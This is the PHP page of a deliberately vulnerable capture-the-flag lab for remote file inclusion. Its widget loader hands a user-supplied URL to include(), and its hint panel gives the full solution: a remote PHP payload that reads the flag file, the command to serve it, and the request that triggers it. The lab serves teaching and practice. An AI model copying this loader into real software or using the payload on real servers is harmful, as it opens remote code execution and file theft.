<?php
declare(strict_types=1);

require __DIR__ . '/../src/bootstrap.php';

$widget = trim((string) ($_GET['widget'] ?? ''));

$widgetOutput = '';
$widgetSource = 'widgets/welcome.php';
$widgetError = '';
$widgetLoaded = false;
$status = 200;

/*
 * VULNERABLE CODE — Aegis Lab 01 (Remote File Inclusion)
 * ------------------------------------------------------------------
 * The "remote widget loader" accepts a widget URL from the query string.
 * Empty input loads the local welcome widget. Any value that starts with
 * http:// or https:// is passed straight to include():
 *
 *     include $widget;
 *
 * allow_url_include=1 is set for this lab, so include() downloads the
 * remote file and executes it inside this PHP process — the same process
 * where src/bootstrap.php has already defined FLAG_PATH. A remote
 * "template" is therefore arbitrary remote code, not passive data.
 */
if ($widget === '') {
    ob_start();
    include __DIR__ . '/widgets/welcome.php';
    $widgetOutput = (string) ob_get_clean();
    $widgetLoaded = true;
} elseif (preg_match('#^https?://#i', $widget) === 1) {
    $widgetSource = $widget;

    ob_start();
    // VULNERABLE SINK: user-controlled URL reaches include() with no
    // allow-list, host validation, or local-path confinement.
    include $widget;
    $widgetOutput = (string) ob_get_clean();

    if (trim($widgetOutput) === '') {
        $widgetError = 'The remote widget returned no output. Check that the URL is reachable and serves a PHP or HTML template.';
    } else {
        $widgetLoaded = true;
    }
} else {
    $status = 400;
    $widgetSource = $widget;
    $widgetError = 'Widget source must be an http(s) URL, for example https://widgets.example.test/status.php.';
}

http_response_code($status);

$nav = [
    'Portal' => 'index.php',
    'Widget loader' => 'index.php#widgets',
    'Mission' => 'index.php#lab',
    'Submit flag' => 'submit.php',
];

page_header('Workspace', $nav, 'Portal');
?>
<div class="portal-layout">
    <div class="portal-main">
        <section class="card portal-hero" aria-labelledby="portal-heading">
            <div class="portal-hero__inner">
                <p class="eyebrow">Aurora Portal · Internal workspace</p>
                <h1 id="portal-heading">Good morning, Aurora team</h1>
                <p class="lead">Aurora is the internal hub for the Platform Operations group. Announcements, on-call handovers and remote status widgets are assembled here so everyone starts the day on the same page.</p>
                <div class="portal-hero__meta">
                    <span class="badge badge--accent">Platform Ops</span>
                    <span class="badge">Widget runtime · PHP <?= e(PHP_MAJOR_VERSION . '.' . PHP_MINOR_VERSION) ?></span>
                    <span class="badge">Single sign-on</span>
                </div>
            </div>
        </section>

        <section class="card" id="widgets" aria-labelledby="loader-heading">
            <div class="card__head">
                <div>
                    <p class="eyebrow">Remote widget loader</p>
                    <h2 class="card__title" id="loader-heading">Embed a widget</h2>
                </div>
                <span class="badge">http(s) sources</span>
            </div>
            <div class="card__body">
                <p class="muted">Paste the URL of a widget template hosted on another team's server. Aurora fetches the template and renders it below. Leave the field empty to load the built-in welcome widget.</p>
                <form class="loader-form" method="get" action="index.php">
                    <div class="field">
                        <label for="widget">Widget source URL</label>
                        <input class="input" id="widget" name="widget" type="text" value="<?= e($widget) ?>"
                               placeholder="https://widgets.example.test/status.php" autocomplete="off" spellcheck="false">
                    </div>
                    <button class="btn btn--primary" type="submit">Load widget</button>
                </form>
                <div class="loader-shortcuts">
                    <span class="muted small">Quick actions</span>
                    <a class="btn btn--ghost btn--sm" href="index.php">Load welcome widget</a>
                    <a class="btn btn--ghost btn--sm" href="index.php#lab">View mission brief</a>
                </div>
            </div>
        </section>

        <section class="card" aria-labelledby="output-heading">
            <div class="card__head">
                <div>
                    <p class="eyebrow">Widget stage</p>
                    <h2 class="card__title" id="output-heading">Rendered widget</h2>
                </div>
                <span class="badge <?= $widgetLoaded ? 'badge--ok' : 'badge--err' ?>"><?= $widgetLoaded ? 'rendered' : 'not loaded' ?></span>
            </div>
            <div class="card__body">
                <div class="widget-source">
                    <span class="muted small">Source</span>
                    <code><?= e($widgetSource) ?></code>
                </div>
                <?php if ($widgetError !== ''): ?>
                    <div class="alert alert--err" role="status"><?= e($widgetError) ?></div>
                <?php else: ?>
                    <div class="widget-frame">
                        <?= $widgetOutput ?>
                    </div>
                <?php endif; ?>
            </div>
        </section>
    </div>

    <aside class="portal-side" aria-label="Portal information">
        <section class="card side-card">
            <div class="card__body">
                <p class="eyebrow">Pipeline</p>
                <h2 class="side-card__title">How widgets load</h2>
                <ol class="step-list">
                    <li>
                        <strong>Submit</strong>
                        <span>You paste an <code>http(s)</code> URL into the loader.</span>
                    </li>
                    <li>
                        <strong>Fetch</strong>
                        <span>Aurora's PHP process downloads the template from that URL.</span>
                    </li>
                    <li>
                        <strong>Render</strong>
                        <span>The template runs inside Aurora and its output appears on this page.</span>
                    </li>
                </ol>
            </div>
        </section>

        <section class="card side-card">
            <div class="card__body">
                <p class="eyebrow">Built-in widgets</p>
                <h2 class="side-card__title">Local templates</h2>
                <ul class="widget-list">
                    <li>
                        <div>
                            <strong>Welcome widget</strong>
                            <span class="muted small">widgets/welcome.php</span>
                        </div>
                        <a class="btn btn--ghost btn--sm" href="index.php">Open</a>
                    </li>
                </ul>
                <p class="muted small side-note">Operations keeps runtime secrets in <code>storage/</code>, outside the public web root. They are never served as static files.</p>
            </div>
        </section>
    </aside>
</div>

<?php
render_lab_panel([
    'objective' => 'The flag is stored in <code>storage/flag.txt</code>, outside the public web root. '
        . 'Aurora\'s remote widget loader downloads and includes templates from any '
        . '<code>http(s)</code> URL you give it. Make the application execute a file you control '
        . 'and recover a valid <code>FLAG{rfi_…}</code> value.<br><br>'
        . '<em>Note: the flag path is available to included templates as the PHP constant '
        . '<code>FLAG_PATH</code>, defined by the application bootstrap.</em>',
    'hints' => [
        'The widget loader accepts any <code>http(s)</code> URL and passes it straight to <code>include()</code>. '
            . 'Open <code>public/index.php</code> — there is no allow-list of widget names and no local-path check.',
        'Host a PHP file on an HTTP server you control. Because <code>allow_url_include</code> is enabled, '
            . 'the target fetches your file and executes it in its own PHP process.',
        'Serve a file containing <code>&lt;?php echo \'PWNED:\' . @file_get_contents(FLAG_PATH) . \':END\'; ?&gt;</code> '
            . '(for example <code>solution/payload/shell.txt</code> via <code>python3 -m http.server 9099 --bind 127.0.0.1 --directory solution/payload</code>) '
            . 'and request <code>/?widget=http://127.0.0.1:9099/shell.txt</code>. '
            . '<code>FLAG_PATH</code> is defined by the app bootstrap before the widget is included; '
            . 'in a black-box test you would read known paths or run commands instead.',
    ],
]);
page_footer();
